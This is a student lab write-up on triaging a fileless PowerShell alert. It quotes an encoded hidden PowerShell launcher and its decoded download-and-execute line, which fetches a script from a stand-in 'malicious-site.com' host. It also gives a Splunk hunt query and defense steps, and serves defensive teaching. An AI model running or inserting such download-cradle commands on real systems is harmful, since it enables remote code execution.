# Lab 13: AI-Assisted SOC Triage: Decoding a Fileless PowerShell Attack

**Tools:** Generative AI (as an analyst assistant), Splunk SPL, EDR alert data · **Platform:** Per Scholas, Security Operations module · **Focus:** Alert triage, threat hunting, detection engineering

## Scenario
I was a Level 1 SOC analyst at a fictional company. At 14:00 the EDR raised a medium-severity "Suspicious Process Execution" alert on a Finance Department workstation:

```
powershell.exe -NoP -NonI -W Hidden -Enc aQBlAHgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...
```

My manager wanted to know three things: is this a false positive or a real incident, has it happened anywhere else on the network, and how do we stop it from happening again?

## What I did
**1. Manual triage first, before using any AI**
- Read the flags on their own. `-Enc` means the command is Base64-encoded to hide what it does. `-NoP` (no profile), `-NonI` (non-interactive) and `-W Hidden` (no window) mean it is built to run without the user seeing anything.
- Weighed the context. A Finance user has no normal reason to run hidden, encoded PowerShell. My hypothesis was that someone, or something, was using PowerShell to download or run malicious code without the user noticing.

**2. AI as a senior-analyst assistant (prompt engineering)**
- Gave the AI a role and a specific job: *"Act as a SOC analyst. Decode this Base64 PowerShell command and explain what it does. Tell me if it is malicious, identify any indicators of compromise, and explain how I should respond to it."*
- Decoded command:
  ```powershell
  iex (New-Object Net.WebClient).DownloadString('http://malicious-site.com/payload.ps1')
  ```
  The command downloads a script and runs it straight from memory with `Invoke-Expression`.
- Asked for a hunt query to check whether any other machine ran it:
  ```spl
  index=* sourcetype=WinEventLog:Security
  (CommandLine="*powershell*" AND CommandLine="*-enc*")
  OR CommandLine="*DownloadString*"
  OR CommandLine="*malicious-site.com*"
  | table _time host user CommandLine
  ```

**3. Checked the AI's work**
- **Accuracy:** the decode matched my hypothesis. The command reaches out to a URL to pull down a PowerShell script.
- **Attack type:** it is a **fileless / living-off-the-land** attack. It uses PowerShell, which is already on the machine, and runs the payload in memory instead of dropping an executable to disk.
- **Detection logic:** I chose to detect on **behavior** (encoded commands, hidden windows, `DownloadString`) rather than a file hash. An attacker can change a hash in seconds, but the behavior stays the same.

**4. Defense plan**
| Layer | Action |
|---|---|
| Endpoint | Restrict who can run PowerShell, allow only trusted or signed scripts, and have the EDR block suspicious PowerShell activity |
| Network | Block the malicious domain at the firewall or DNS filter so the download fails |
| Detection | Keep a standing SIEM alert for PowerShell running with encoded commands or hidden windows, so the next attempt is caught quickly |

## Indicators of compromise
- Process: `powershell.exe` with `-NoP -NonI -W Hidden -Enc`
- Technique: `IEX` plus `Net.WebClient.DownloadString` (in-memory download and execute)
- Network: `malicious-site.com/payload.ps1`

## Security takeaways
- **Do the human analysis first.** Forming my own hypothesis before asking the AI is what let me catch whether its answer made sense, instead of trusting it blindly.
- **AI speeds up the tedious parts:** decoding, drafting SPL, and writing up a response. The analyst still owns the verdict.
- **Behavior-based detections outlast signature-based ones** against fileless attacks.
- MITRE ATT&CK mapping: T1059.001 (PowerShell), T1027 (Obfuscated Files or Information), T1105 (Ingress Tool Transfer).
